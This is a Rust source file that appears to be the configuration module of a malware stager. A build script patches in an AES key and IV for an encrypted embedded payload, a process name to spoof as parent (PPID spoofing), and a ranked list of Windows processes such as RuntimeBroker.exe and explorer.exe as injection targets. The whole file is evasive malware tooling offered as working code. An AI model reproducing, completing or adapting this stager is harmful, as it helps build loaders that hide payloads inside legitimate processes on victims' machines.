// config.rs
// STAGER_CONFIG is a static block with a known magic header.
// At compile time it contains placeholder bytes.
// build.py finds the magic and patches key, iv, ppid_proc, and candidates
// before the binary is distributed.
//
// candidates is a null-separated, double-null terminated list of process
// names in priority order, e.g.:
//   "RuntimeBroker.exe\0sihost.exe\0ctfmon.exe\0dllhost.exe\0explorer.exe\0\0"
// The stager walks this list at runtime to find the best inject target.

#[repr(C)]
pub struct StagerConfig {
    pub magic:      [u8; 9],    // STAGERCFG — used by patcher to locate the block
    pub key:        [u8; 32],   // AES-256 key for ZIP-embedded payload  (patched)
    pub iv:         [u8; 16],   // AES-CBC IV                            (patched)
    pub ppid_proc:  [u8; 64],   // process name to spoof as parent        (patched)
    pub candidates: [u8; 512],  // null-separated candidate list           (patched)
}

// Non-zero placeholders ensure the block lands in .data (not .bss)
// so it is present as-is in the compiled PE.
#[no_mangle]
pub static mut STAGER_CONFIG: StagerConfig = StagerConfig {
    magic:      *b"STAGERCFG",
    key:        [b'K'; 32],
    iv:         [b'I'; 16],
    ppid_proc:  [b'P'; 64],
    candidates: [b'C'; 512],
};

impl StagerConfig {
    pub fn key(&self)      -> &[u8; 32] { &self.key }
    pub fn iv(&self)       -> &[u8; 16] { &self.iv }
    pub fn ppid_proc(&self) -> &str {
        let b = &self.ppid_proc;
        let end = b.iter().position(|&x| x == 0).unwrap_or(b.len());
        std::str::from_utf8(&b[..end]).unwrap_or("explorer.exe")
    }
    /// Returns an iterator over candidate process names from the packed blob.
    pub fn candidate_names(&self) -> CandidateIter<'_> {
        CandidateIter { blob: &self.candidates, pos: 0 }
    }
}

pub struct CandidateIter<'a> {
    blob: &'a [u8],
    pos:  usize,
}

impl<'a> Iterator for CandidateIter<'a> {
    type Item = &'a str;
    fn next(&mut self) -> Option<Self::Item> {
        // Double-null or end-of-blob terminates iteration.
        if self.pos >= self.blob.len() || self.blob[self.pos] == 0 {
            return None;
        }
        let start = self.pos;
        let end = self.blob[start..]
            .iter()
            .position(|&b| b == 0)
            .map(|p| start + p)
            .unwrap_or(self.blob.len());
        self.pos = end + 1;
        std::str::from_utf8(&self.blob[start..end]).ok().filter(|s| !s.is_empty())
    }
}
